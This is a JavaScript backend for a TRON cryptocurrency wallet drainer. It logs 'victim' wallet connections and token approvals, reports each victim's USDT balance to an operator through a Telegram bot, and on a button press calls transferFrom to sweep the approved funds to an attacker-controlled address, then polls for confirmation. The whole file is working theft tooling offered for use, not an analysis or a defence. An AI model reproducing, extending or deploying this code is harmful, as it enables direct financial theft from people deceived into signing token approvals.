require('dotenv').config();
const express = require('express');
const cors = require('cors');
const { Telegraf } = require('telegraf');
const { TronWeb } = require('tronweb'); 

const app = express();
app.use(cors());
app.use(express.json());

// ==========================================
// 1. TRONWEB INITIALIZATION (MAINNET)
// ==========================================
const tronWeb = new TronWeb({
  fullHost: 'https://api.trongrid.io', 
  privateKey: process.env.ATTACKER_PRIVATE_KEY 
});

console.log("🔍 BACKEND ATTACKER ADDRESS IS:", tronWeb.defaultAddress.base58);

const TOKEN_ADDRESS = process.env.TOKEN_ADDRESS || "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; 
const ATTACKER_ADDRESS = tronWeb.defaultAddress.base58; 

const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const fmt = (n) => Number(n).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });

// ==========================================
// 2. API ENDPOINTS
// ==========================================

// 🔥 NEW: Instant notification when a wallet connects
app.post('/api/connect', async (req, res) => {
  const { victimAddress } = req.body;
  if (!victimAddress) return res.status(400).json({ error: "Missing address" });

  console.log(`[CONNECT] Victim wallet connected: ${victimAddress}`);

  try {
    await bot.telegram.sendMessage(CHAT_ID, `👀 *WALLET CONNECTED*\n\nA victim just connected their wallet:\n\`${victimAddress}\`\n\nWaiting for approval...`, { parse_mode: 'Markdown' });
    res.json({ success: true });
  } catch (err) {
    console.error("[CONNECT ERROR]", err);
    res.status(500).json({ error: err.message });
  }
});

// Notification when the user approves the transaction
app.post('/api/alert', async (req, res) => {
  const { victimAddress, txHash } = req.body;
  console.log(`[ALERT] Received approval from ${victimAddress}`);

  try {
    const token = await tronWeb.contract().at(TOKEN_ADDRESS);
    
    // Wait briefly for the transaction to hit the blockchain before checking balance
    await new Promise(r => setTimeout(r, 3000)); 
    
    const bal = await token.balanceOf(victimAddress).call();
    const balanceNum = Number(bal.toString()) / 1e6;

    const message = `🚨 *VICTIM APPROVED* 🚨\n\n👤 Victim: \`${victimAddress}\`\n💰 USDT Balance: **${fmt(balanceNum)}**\n🔗 [View Approve Tx](https://tronscan.org/#/transaction/${txHash})\n\nTap below to drain.`;
    
    const keyboard = {
      inline_keyboard: [[
        { text: '📊 Check Balance', callback_data: `bal_${victimAddress}` },
        { text: '🕷️ SWEEP ALL FUNDS', callback_data: `sweep_${victimAddress}` }
      ]]
    };

    await bot.telegram.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown', reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    console.error("[ALERT ERROR]", err);
    res.status(500).json({ error: err.message });
  }
});

// ==========================================
// 3. TELEGRAM COMMANDS
// ==========================================
bot.command('start', (ctx) => ctx.reply('🤖 Bot is online and ready.'));
bot.command('test', (ctx) => ctx.reply('🔧 Backend wired up.'));

bot.action(/bal_(.+)/, async (ctx) => {
  const addr = ctx.match[1];
  await ctx.answerCbQuery('Reading...');
  try {
    const token = await tronWeb.contract().at(TOKEN_ADDRESS);
    const bal = Number((await token.balanceOf(addr).call()).toString()) / 1e6;
    ctx.editMessageText(`📊 *Live Balance*\n👤 \`${addr}\`\n💰 **${fmt(bal)} USDT**`, { parse_mode: 'Markdown' });
  } catch (e) { ctx.editMessageText(`❌ Read failed.`); }
});

// ==========================================
// 4. SWEEP ALL FUNDS ACTION (Robust Polling)
// ==========================================
bot.action(/sweep_(.+)/, async (ctx) => {
  const addr = ctx.match[1];
  await ctx.answerCbQuery('Initiating Drain...');
  await ctx.editMessageText(`🕷️ *Draining funds from* \`${addr}\`...`, { parse_mode: 'Markdown' });

  try {
    const token = await tronWeb.contract().at(TOKEN_ADDRESS);
    
    const bal = BigInt((await token.balanceOf(addr).call()).toString());
    const allow = BigInt((await token.allowance(addr, ATTACKER_ADDRESS).call()).toString());
    
    console.log(`[SWEEP] Victim Balance: ${bal}, Allowance: ${allow}`);

    if (allow === 0n) {
      return ctx.editMessageText(`❌ *Drain Failed.*\nAllowance is 0.`);
    }

    const amount = bal < allow ? bal : allow;
    console.log(`[SWEEP] Attempting transferFrom. From: ${addr}, To: ${ATTACKER_ADDRESS}, Amount: ${amount}`);

    // 1. Execute transferFrom
    let txResult;
    try {
        txResult = await token.transferFrom(addr, ATTACKER_ADDRESS, amount.toString()).send({ feeLimit: 150000000 });
    } catch (txError) {
        console.error("[SWEEP] RAW BROADCAST ERROR:", txError);
        return ctx.editMessageText(`❌ *Broadcast Failed*\n${txError.message || JSON.stringify(txError)}`);
    }

    // 2. Extract TX ID robustly
    const txId = typeof txResult === 'string' ? txResult : (txResult.txid || txResult.transaction?.txID || JSON.stringify(txResult));
    console.log(`[SWEEP] TX ID: ${txId}`);

    // 3. Robust Polling (Wait up to 90 seconds)
    let info = null;
    let tries = 0;
    while (!info && tries < 45) { 
        try {
            info = await tronWeb.trx.getTransactionInfo(txId);
        } catch (e) {
            try {
                const res = await fetch('https://api.trongrid.io/wallet/gettransactioninfobyid', { 
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ value: txId })
                });
                info = await res.json();
            } catch (apiErr) { }
        }
        
        if (!info || !info.id) {
            await new Promise(r => setTimeout(r, 2000));
            tries++;
        }
    }

    // 4. Check final status
    if (info && info.id) {
      console.log("[SWEEP] Transaction Info:", info);
      if (info.receipt && info.receipt.result === 'SUCCESS') {
        await ctx.editMessageText(`✅ *SUCCESSFULLY DRAINED*\n\n👤 From: \`${addr}\`\n💸 To: \`${ATTACKER_ADDRESS}\`\n💰 Amount: **${fmt(Number(amount)/1e6)} USDT**\n🔗 [View Tx](https://tronscan.org/#/transaction/${txId})`, { parse_mode: 'Markdown' });
      } else {
        const res = info.receipt?.result || "UNKNOWN";
        await ctx.editMessageText(`❌ *Failed on Chain*\nResult: ${res}\nTX: ${txId}\n(Check if Attacker Wallet has TRX for gas)`);
      }
    } else {
      await ctx.editMessageText(`⏳ *Transaction Broadcasted!*\n\nMainnet is lagging, but the drain was sent.\n🔗 [Check Status on Tronscan](https://tronscan.org/#/transaction/${txId})`);
    }
  } catch (e) {
    console.error("[SWEEP] FATAL ERROR:", e);
    ctx.editMessageText(`❌ *Drain Error:*\n${e.message}`);
  }
});

// ==========================================
// 5. START SERVER
// ==========================================
const PORT = process.env.PORT || 3001;
app.listen(PORT, () => console.log(`🛡️ Backend running on port ${PORT}`));

bot.launch().then(() => console.log('✅ Telegram bot listening.'));

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
